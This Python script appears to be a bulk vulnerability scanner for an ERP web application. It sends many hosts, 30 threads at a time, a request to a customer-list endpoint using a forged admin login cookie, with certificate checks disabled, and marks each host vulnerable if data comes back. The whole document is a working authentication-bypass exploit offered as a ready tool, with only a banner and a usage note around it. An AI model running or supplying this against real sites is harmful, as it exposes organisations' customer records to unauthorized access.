import argparse
import textwrap
from enum import verify
from multiprocessing.dummy import Pool
import requests,warnings
import urllib3
urllib3.disable_warnings()
def main():
    banner=r"""
    .================================================================.
    ||                           SCANNER                            ||
    ||             Exp： Python3 Scanner.py -h                      ||
    |'--------------------------------------------------------------'|
    ||                           HEELO,WORLD                        ||
    |'=============================================================='|
    """
    print(banner)
    parser=argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,epilog=textwrap.dedent('使用说明:将漏洞验证内容编写至POCS.py文件'))
    parser.add_argument("-u",dest="url",type=str,help="URL")
    parser.add_argument("-f",dest="file",type=str,help="FILE")
    args=parser.parse_args()
    urls=[]
    if args.url:
        if 'http' in args.url:
            urls.append(args.url)
        else:
            urls.append(f"http://{args.url}")
    elif args.file:
        try:
            with open(args.file,'r+')as f:
                for domain in f:
                    domain=domain.strip()
                    if 'http' in domain:
                        urls.append(domain)
                    else:
                        urls.append(f"http://{domain}")
        except Exception as e:
            print(e)
    pool=Pool(30)
    pool.map(check,urls)
def check(domain):
    url=f"{domain}/json_db/kefu_list.aspx?stype=0&_search=false&nd=1751246532981&rows=25&page=1&sidx=id&sord=asc"
    headers={
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/77.0.3029.68 Safari/537.36',
        'Cookie': 'pyerpcookie=loginname=admin'
    }
    try:
        response=requests.get(url=url,headers=headers,verify=False,timeout=3)
        if(response.status_code==200 and "id" in response.text):
            print(f"[+]{domain}存在漏洞")
        else:
            print(f"[-]{domain}不存在漏洞")
    except Exception as e:
        pass
if __name__=='__main__':
    main()
